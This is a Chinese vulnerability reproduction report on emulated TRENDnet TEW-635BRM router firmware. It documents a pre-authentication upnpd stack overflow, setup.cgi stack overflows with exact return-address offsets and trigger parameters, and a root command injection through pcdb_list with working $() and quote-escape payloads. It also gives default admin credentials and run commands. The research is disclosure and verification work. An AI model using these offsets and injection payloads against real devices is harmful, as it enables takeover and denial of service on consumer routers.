# 其余漏洞复现报告（CVE-TBD：F5 / F6 / F7）

**TRENDnet TEW-635BRM 1.00.1C（hardware v1.0R）—— 在已有 QEMU 固件环境中复现公告里尚未分配 CVE 编号的漏洞**

| | |
|---|---|
| 固件 | TEW-635BRM v1.0R，firmware **1.00.1C**（`fw_tew-635brm_v1.0.zip`，sha256 `5e24ec70f7e859aa232e662a7e3826768d0275b80fdb93ea81b8d6185e5212c8`） |
| 镜像 | `yixuan/tew-635brm:1.00.1C`（Docker；QEMU malta + 主线 6.1.194 MIPS BE 4KB 页内核 + 固件原 rootfs） |
| 公告来源 | `work/advisory/README.md`（F5）、`work/advisory2/F6_README.md`（F6）、`work/advisory2/F7_README.md`（F7）；标题均为 **[CVE-TBD]**，同根因在兄弟产品 TEW-657BRM 上已公开为 CVE-2026-5350 / 5349 / 5352 及 upnpd 溢出（见各 README） |
| 端口 | `127.0.0.1:18083` → guest 49152 upnpd；`127.0.0.1:18090` → guest 80 `mini_httpd` + `/setup.cgi` |
| 登录 | HTTP Basic `admin:password`（固件出厂默认；F5 的 UPnP 接口**不需要认证**） |
| 结论 | **4 项全部 PASS**（F6 的两个 action 合为一个 PoC、F7 的两个分支各一个 PoC） |

---

## 0. 总结

| 条目 | 组件 / 入口 | 类型 | 结论 | 证据（可复核） |
|---|---|---|---|---|
| **F5** `upnpd` `AddPortMapping` | `/usr/sbin/upnpd` `addPortForward` @ `0x406f18`，`NewInternalClient` | **预认证**栈溢出（CWE-121），saved `ra` 偏移 **259** | **PASS** | `'A'*259+'ZZZZ'` → 串口 `SIGSEGV to upnpd ... epc = 5a5a5a5a ... ra = 5a5a5a5a`；随后 49152 完全不应答（全部线程死亡，预认证 DoS） |
| **F6a** `setup.cgi` `add_apcdb` | `0x40b53c`，`mac_pc_dba` | 栈溢出（CWE-121），saved `ra` 偏移 **4420** | **PASS** | `'A'*4420+'ZZZZ'` → 串口 `SIGSEGV to setup.cgi ... epc = ra = 5a5a5a5a`；`'E'*5000` → `epc = ra = 0x45454545`（PC 完全受控） |
| **F6b** `setup.cgi` `update_pcdb` | `0x40ba68`，`mac_pc_dba` | 栈溢出（CWE-121），saved `ra` 偏移 **4428** | **PASS**（触发条件与公告不同，见 §2.2） | `h_ip_type=dhcp_auto` + `this_file=pc_db.htm` + `next_file=pc_db.htm` + `'A'*4428+'ZZZZ'` → 串口 `SIGSEGV to setup.cgi ... epc = ra = 5a5a5a5a`；`'E'*5000` → `0x45454545` |
| **F7a** `setup.cgi` `edit` `pcdb_list` | `0x409ac0`，`this_file=pc_dba.htm` 分支 | OS 命令注入（CWE-78），`system()` 以 root 执行 | **PASS** | 两个原语 `Z$(/bin/echo <nonce> >/usr/www/<f>)` 与 `x";/bin/echo <nonce> >/usr/www/<f>;"`：随机 nonce 文件生成并经 HTTP 读回；良性 `pcdb_list=0` 与裸 `;` 对照均不生成文件（`;` 在双引号内是字面量） |
| **F7b** `setup.cgi` `edit` `next_file` | `0x409ac0`，`this_file=fw_rules.htm` 分支，需 `out_sel=1` | 栈溢出（CWE-121），saved `ra` 偏移 **564** | **PASS** | `'A'*564+'ZZZZ'` → 串口 `SIGSEGV to setup.cgi ... epc = ra = 5a5a5a5a`；`'A'*568` → `epc = 0x41414141`；良性 `next_file=index.htm` 返回 200、无崩溃 |

---

## 1. 环境

与 `REPORT-5CVE.md` 第 1 节相同（同一镜像、同一 init：关 ASLR、QEMU malta、
主线 6.1.194 MIPS BE 4KB 页内核、固件原 rootfs）。新增复现只需注意：

- **串口日志**：`docker exec tew635brm cat /var/log/device.log`（或 `docker logs tew635brm`）。
  PoC 都通过 `--console-cmd` / 环境变量 `TEW_CONSOLE_CMD` 在请求前后读该日志并求差，
  断言内核 `SIGSEGV to <proc>` 的 `epc`/`ra`。
- **printk 限流**：短时间连续 SIGSEGV 会被内核限流、日志里不出现 trace。
  PoC 在每次崩溃请求前固定等 ≥6 s，崩溃后再等 2–3 s 收日志；手工测时也要拉开间隔。
- **崩溃的影响面**：
  - F5 的溢出在 `upnpd` 主进程里，**整进程（全部线程）死亡**，49152 停止应答，
    需要重建容器才能继续其他 F5 测试；
  - F6/F7 崩溃的是 `setup.cgi` CGI 子进程，`mini_httpd` 主进程存活，Web 继续可用。
- `run_extra.sh` 每项起一个**全新容器**，避免 F5 的进程死亡影响后面的项。

---

## 2. 复现方法与判定（逐项）

### 2.1 F5 — `upnpd` `AddPortMapping` 预认证栈溢出

- 入口：`POST http://<target>:<port>/upnp/control/WANIPConn1`，
  `SOAPAction: urn:schemas-upnp-org:service:WANIPConnection:1#AddPortMapping`，**无认证**。
- 根因（`addPortForward` @ `0x406f18`）：`addiu sp,sp,-0x150`，`sw ra,0x14c(sp)`，
  缓冲区在 `sp+0x28`；两处 `sprintf` 把 `NewInternalClient` 原样拼进 iptables
  命令（第一处模板 `/usr/sbin/iptables -t nat -I PREROUTING -d %s -p %s --dport %d -j DNAT --to %s:%d`，
  第二处模板 `/usr/sbin/iptables -I FORWARD -d %s -p %s --dport %d -j ACCEPT`，前缀 33 字节），
  随后 `system()`。第二处 `sprintf` 的前缀 33 + `NewInternalClient` 偏移 259 = 292 = `0x14c - 0x28`，命中 saved `ra`。
- PoC：`poc/poc_f5_upnpd_overflow.py`。
  - 对照：良性 `NewInternalClient=192.168.10.100` → HTTP 200 `AddPortMappingResponse`，串口无新 `SIGSEGV`。
  - 利用：`NewInternalClient = 'A'*259 + 'ZZZZ'` → 串口
    `do_page_fault(): sending SIGSEGV to upnpd for invalid read access from 5a5a5a5a` /
    `epc = 5a5a5a5a in libc.so.0[77db2000+3c000]` / `ra  = 5a5a5a5a ...`。
  - 附加证据：崩溃后 `GET /gateway.xml` 连接失败（upnpd 全部线程死亡）。
  - 手工标定记录：600 字节 De Bruijn → `epc = ra = 0x41202d70`（与公告的 260 字节 De Bruijn 结果一致）；
    `'E'*5000` 同样崩溃（进程死亡）。
- 判定：串口 `epc`/`ra` 均由 payload 的标记经固定偏移得出（`0x5a5a5a5a`）→ PC 控制 + 守护进程崩溃。
  这是崩溃类漏洞，**没有**在这条路径上做 `system()` 链接/ROP 链。

### 2.2 F6 — `setup.cgi` `add_apcdb` / `update_pcdb` 的 `mac_pc_dba` 栈溢出

- 根因（两个 action 相同代码块，不同栈帧）：
  `if (strcmp(find_val(req,"h_mac_type"), "fixed") == 0) strcpy(buf18, find_val(req,"mac_pc_dba"));`，
  `buf18` 在 `sp+64`（18 字节）。
  - `add_apcdb` @ `0x40b53c`：`addiu sp,sp,-4488`，`sw ra,4484(sp)` → 偏移 **4420**。
  - `update_pcdb` @ `0x40ba68`：`addiu sp,sp,-4496`，`sw ra,4492(sp)` → 偏移 **4428**。
- PoC：`poc/poc_f6_pcdb_overflow.py`（一个 PoC 两个 action）。
  - `add_apcdb`：`todo=add_apcdb, h_ip_type=fixed, h_mac_type=fixed, h_pcdb_list=-1,
    c4_add_IP=192.168.20.50, add_pc_name=ctl, this_file=pc_db.htm, next_file=pc_dba.htm`
    （`this_file` 在良性对照请求也必须带，否则结尾的 `html_parser(NULL)` 先在 `strstr`
    崩溃，见 `runs/run_extra.log` 的首次 F6 失败记录）
    - 对照：`mac_pc_dba=00:11:22:33:44:55` → HTTP 200，无 `SIGSEGV`。
    - 利用：`mac_pc_dba='A'*4420+'ZZZZ'` → HTTP 200（响应体是 `<script> alert("MAC address invalid ."); </script>`，
      CGI 子进程在返回前已崩，但响应仍被写出）→ 串口 `SIGSEGV to setup.cgi ... epc = ra = 5a5a5a5a`。
    - 复核：`'E'*5000` → `epc = ra = 0x45454545`（公告的 PC 完全受控结论）；`'A'*4428+'ZZZZ'` → `epc=0x41414141`（偏移 4428 落在别处，证伪 4428 是 add_apcdb 的 ra 偏移）。
  - `update_pcdb`：PoC 使用 `todo=update_pcdb, h_ip_type=dhcp_auto, h_mac_type=fixed,
    h_pcdb_list=-1, c4_add_IP=192.168.10.50, add_pc_name=x, this_file=pc_db.htm, next_file=pc_db.htm`
    - 利用：`mac_pc_dba='A'*4428+'ZZZZ'` → HTTP 200 HTML → 串口 `SIGSEGV to setup.cgi ... epc = ra = 5a5a5a5a`。
    - 复核：`'E'*5000` → `epc = ra = 0x45454545`；`'A'*4420+'ZZZZ'` 不崩（证明 4420 不是 update_pcdb 的 ra 偏移）。
  - 对照/收尾：崩溃后 `mini_httpd` 仍响应 `GET /index.htm`。
- **与公告的差异（如实）**：公告的 `update_pcdb` 触发参数是 `h_ip_type=fixed, next_file=pc_dba.htm`，
  并声称 `'E'*5000` 给出 `epc=0x45454545`。在本镜像（malta 6.1.194）里，这组参数在 `strcpy` 之后的
  业务路径先触发 libc `memcpy` 写栈顶（`invalid write access to 7fffd000`，`epc=0x77f21764` in libc，
  `ra=0x77f17c84`），即溢出字符串在 `sprintf("%s;%s;%s;%d;%d", ...)` / nvram 写入阶段就把栈顶写坏，
  **还没等到函数返回到被覆盖的 `ra`**。因此公告那组参数在本环境里复现出的是“同一溢出导致的更早崩溃”，
  不是 `epc=0x45454545`。改用 `h_ip_type=dhcp_auto` 且 `this_file=pc_db.htm`、`next_file=pc_db.htm`
  后，函数正常走到返回，`ra` 偏移 4428 的受控崩溃被复现出来（`epc=ra=0x5a5a5a5a` / `0x45454545`）。
  这是环境（内核/栈布局）差异，不是漏洞不存在。

### 2.3 F7a — `setup.cgi` `edit` `pcdb_list` 命令注入

- 根因（`edit` @ `0x409ac0`，`this_file=pc_dba.htm` 分支）：
  `sprintf(cmd, "/bin/echo \"ruleSelect123= %s \" >> /tmp/yiyi", pcdb_list); system(cmd);`
  （`cmd` 为 504 字节栈缓冲，`sprintf` 本身也无长度限制——公告提及的次级溢出面，本次未单独利用）。
- PoC：`poc/poc_f7_edit_pcdb_list.py`。
  - 对照 1：`pcdb_list=0` → HTTP 200，证据文件 404。
  - 对照 2：`pcdb_list=x;/bin/echo <nonce> >/usr/www/<proof>` → HTTP 200，文件 404
    （**`;` 在双引号内是字面量，不注入**）。
  - 利用 1（命令替换）：`Z$(/bin/echo <nonce> >/usr/www/f7sub_<nonce>.txt)` → HTTP 200，
    `GET /f7sub_<nonce>.txt` 读回 nonce。
  - 利用 2（引号逃逸）：`x";/bin/echo <nonce> >/usr/www/f7quo_<nonce>.txt;"` → HTTP 200，
    `GET /f7quo_<nonce>.txt` 读回 nonce。
- 判定：随机 nonce 事先不存在于设备，只有注入命令在 root CGI 上下文执行才会生成并可从 HTTP 读回。
- 说明：公告的复现用的是 `/tmp/e1`、`/tmp/e2`；本 PoC 把证据放到 web root 的随机文件以便经 HTTP
  复核，未去读容器 `/tmp`（也不依赖它）。

### 2.4 F7b — `setup.cgi` `edit` `fw_rules.htm` 分支 `next_file` 栈溢出

- 根因（`edit` @ `0x409ac0`）：`addiu sp,sp,-0x250`；`sw ra,0x24c(sp)`；`strcpy(sp+0x18, next_file)`，
  20 字节缓冲；分支要求 `out_sel` 存在（缺失时 `atoi(NULL)` 先崩）；结尾 `html_parser(next_file)` 对
  不含 `.htm` 的名字直接返回，随后消费被覆盖的 `ra`。偏移 `0x24c - 0x18 = 564`。
- PoC：`poc/poc_f7_next_file_overflow.py`。
  - 对照：`out_sel=1, next_file=index.htm` → HTTP 200，无新 `SIGSEGV`。
  - 利用：`todo=edit, this_file=fw_rules.htm, out_sel=1, next_file='A'*564+'ZZZZ'` →
    HTTP 连接被关闭（CGI 子进程崩溃，无响应体）→ 串口 `SIGSEGV to setup.cgi for invalid read access from 5a5a5a5a` / `epc = 5a5a5a5a` / `ra = 5a5a5a5a`。
  - 复核：`'A'*568` → `epc = ra = 0x41414141`（564+4=568 才覆盖完整个 `ra`）；
    600 字节 De Bruijn → `epc`/`ra` 为模式串在偏移 564 处的字（公告为 `0x42414341`）。
  - 收尾：崩溃后 `mini_httpd` 仍响应 `GET /index.htm`。
- **阈值/限流备注**：手工标定时 560/562/564 字节无标记 payload 时连接同样被关闭，但串口 trace
  有时因 printk 限流没有出现；带 `ZZZZ` 标记的 564 字节 payload 在间隔 ≥6 s 时稳定得到
  `epc=ra=0x5a5a5a5a` 的 trace。PoC 里已内置 ≥6 s 间隔。

---

## 3. 抓包证据

每个条目由 `run_extra.sh` 在**全新容器 + 独立 dumpcap 会话**里运行
（`lo`，F5 抓 `tcp port 18083`，F6/F7 抓 `tcp port 18090`；先起抓包、跑完 PoC 等
响应落盘后再停 dumpcap）。产出：

- `evidence/F5-upnpd-addportmapping-overflow.pcap` + `.dumpcap.log` + `.console.log`
- `evidence/F6-setup.cgi-pcdb-overflow.pcap` + `.dumpcap.log` + `.console.log`
- `evidence/F7-edit-pcdb_list-injection.pcap` + `.dumpcap.log`
- `evidence/F7-edit-next_file-overflow.pcap` + `.dumpcap.log` + `.console.log`
- `runs/repro-verify-F*.log`：经 `repro-verify.sh` 的完整输出
- `runs/run_extra.log`：`run_extra.sh` 首次全流程日志（其中 F6 首跑因 PoC 良性对照
  漏传 `this_file=pc_db.htm`，使对照请求自身触发 `html_parser(NULL)` 的 SIGSEGV，
  导致“良性无崩溃”检查判负；两条溢出利用本身均已是 YES）
- `runs/run_extra_f6.log`：补上 `this_file` 后 `./run_extra.sh yixuan/tew-635brm:1.00.1C 18090 F6`
  重跑 F6 的日志，四项检查全 YES、PASS；`evidence/F6-*.pcap` 与 `.console.log` 为此次重跑捕获
- `evidence/by-cve/MAP.tsv` 增加对应行（**唯一归属表**），
  `scripts/build-by-cve.sh` 重新生成 `evidence/by-cve/*.pcap`、`SHA256SUMS`、`INDEX.md`
  和 `evidence/CVE-batch-tew635brm.pcap`（含新增条目）；
  `evidence/SHA256SUMS` 更新为全部 pcap 的校验（`cd evidence && sha256sum -c SHA256SUMS`）

命名说明：这些公告标题是 **CVE-TBD**，尚无 CVE 编号，因此按“条目编号 + 内容”命名
（`F5-…` / `F6-…` / `F7-…`），不伪造 CVE 文件名；by-cve 下标也同样用这些条目名。
串口 `SIGSEGV` trace 不在 pcap 里（在 `.console.log` / `runs/repro-verify-F*.log`），
pcap 记录的是触发的 HTTP/SOAP 请求与响应。

---

## 4. 运行

```sh
# 镜像
docker load -i dist/yixuan-tew-635brm-1.00.1C.tar
# 一键：每个条目全新容器 + 各自 dumpcap + repro-verify + by-cve 索引
./run_extra.sh

# 或手动逐个（F5 崩溃会杀死 upnpd，需重建容器）：
docker rm -f tew635brm; docker run -d --name tew635brm \
  -p 127.0.0.1:18083:8000 -p 127.0.0.1:18090:8001 yixuan/tew-635brm:1.00.1C
timeout 90 bash -c 'until curl -sf --noproxy "*" -u admin:password http://127.0.0.1:18090/index.htm >/dev/null; do sleep 1; done'
timeout 40 bash -c 'until curl -sf --noproxy "*" http://127.0.0.1:18083/gateway.xml >/dev/null; do sleep 1; done'

TEW_CONSOLE_CMD='docker exec tew635brm cat /var/log/device.log' \
  python3 poc/poc_f5_upnpd_overflow.py --target http://127.0.0.1:18083
TEW_CONSOLE_CMD='docker exec tew635brm cat /var/log/device.log' \
  python3 poc/poc_f6_pcdb_overflow.py --target http://127.0.0.1:18090
python3 poc/poc_f7_edit_pcdb_list.py --target http://127.0.0.1:18090
TEW_CONSOLE_CMD='docker exec tew635brm cat /var/log/device.log' \
  python3 poc/poc_f7_next_file_overflow.py --target http://127.0.0.1:18090
```

- F5 若省略 console 断言，PoC 无法证明 PC 控制（只剩“服务死了”的 DoS 证据），
  因此务必带 `--console-cmd` / `TEW_CONSOLE_CMD`。
- F6、F7b 同理；F7a 的证据是 HTTP nonce 回读，不依赖串口。

---

## 5. 与公告的对照

| 公告要点 | 实测 |
|---|---|
| F5：`addPortForward` 256 字节栈缓冲，`NewInternalClient` 等超长 → 溢出；600 字节杀全部线程；260 字节 De Bruijn → `epc=ra=0x41202d70` | **一致**；本环境 saved `ra` 偏移实测 **259**（第二处 `sprintf` 前缀 33 + 259 = 292 = `0x14c-0x28`），`ZZZZ` 标记 → `epc=ra=0x5a5a5a5a`；600B De Bruijn → `0x41202d70` 一致；进程死亡、49152 停止应答 |
| F6：`add_apcdb`（5349 同根因）/ `update_pcdb`（5350 同根因）在 `h_mac_type=fixed` 时 `strcpy` 18 字节栈缓冲；`'E'*5000` → `epc=0x45454545` | **add_apcdb 一致**（ra 偏移 4420，`0x45454545` 复现）；**update_pcdb 部分一致**：公告参数组合在本镜像先崩在 `memcpy`（写栈顶 `7fffd000`），换用 `h_ip_type=dhcp_auto` + `this_file=pc_db.htm` + `next_file=pc_db.htm` 后复现 `ra` 偏移 4428 的受控崩溃（`5a5a5a5a` / `0x45454545`） |
| F7a：`pcdb_list` 进 `sprintf(… echo \"ruleSelect123= %s \" …)` + `system()`；`;` 无效，`$()` 与 `"` 逃逸有效 | **一致**；两种原语均执行并以 HTTP 回读 nonce；良性 `0` 与裸 `;` 对照均不生成文件 |
| F7b：`edit` `fw_rules.htm` 分支 `next_file` 进 20 字节缓冲，`ra` 偏移 564，需 `out_sel=1`，560 不崩 / 568 崩，600B De Bruijn → `0x42414341` | **一致**；`ZZZZ` 标记在 564 → `epc=ra=0x5a5a5a5a`；568 → `epc=0x41414141`；`out_sel=1` 必需（PoC 对照与利用均带） |

---

## 6. 限制 / 没测的部分（如实）

- **不是真机**：QEMU malta（TCG）+ 主线 6.1.194 内核，栈布局/地址与真机 Linux 2.6 不同；
  所有偏移（F5 259、F6 4420/4428、F7b 564）是**本固件二进制 + 本环境**实测值，
  公告在 FirmAE 里的偏移（如 F7b 的 De Bruijn `0x42414341`）与静态 `ra` 偏移（564）一致，
  F5/F6 未见公告给出的精确偏移，只给了 `epc` 值；本报告给出可复核的精确偏移与标记证据。
- **没有做 ROP / 命令执行链**：F5、F6、F7b 只证明到“saved `ra`/PC 完全受控 + 进程崩溃”
  （与公告一致，公告也只说 “ROP-based code execution is realistic”）。F7a 是真命令执行（root）。
- **F6 `update_pcdb` 的公告参数组合**在本镜像先触发更早的 `memcpy` 栈顶写崩（见 §2.2），
  没有在 malta 上复现出公告那组的 `epc=0x45454545`；本报告给出到达受控 `ra` 的替代参数组合，
  并如实注明差异。若需严格按公告参数复现，需要在固件的真机/原 FirmAE 内核上验证（未做）。
- **F7a 的 `sprintf` 次级溢出**（504 字节 `cmd` 缓冲）公告提到“tracked separately”，本次未单独做。
- **F7b 的 560–564 阈值**：手工用无标记 `'A'*n` 测到 560–564 连接同样被关闭（CGI 子进程死），
  但串口 trace 受 printk 限流影响有时不出现；稳定证据用 564 偏移 + `ZZZZ` 标记，
  568 字节确认 `epc=0x41414141`。公告的“560 不崩”在本环境的串口日志里没有观察到
  （连接层面已断），已如实记录。
- **printk 限流**：内核在短时间内重复 `do_page_fault` 打印时会抑制后续 trace；
  PoC 内置 ≥6 s 间隔，手工连续测试时需重试或延长间隔。
- **认证**：F5 是**预认证**（UPnP SOAP 无鉴权）；F6/F7 用出厂默认 `admin:password`，
  与公告的 “authenticated attacker” 前提一致（依赖出厂凭据或与预认证漏洞串联）。
- **崩溃后的容器状态**：F5 崩溃后 upnpd 不再响应，未在容器里做自动重启（`run_extra.sh`
  每项起全新容器）；F6/F7 的 CGI 子进程崩溃不影响 `mini_httpd`。
- **未对照修复版本**（厂家无更新固件），且这些公告条目本身仍是 CVE-TBD，没有正式 CVE 编号可引用。
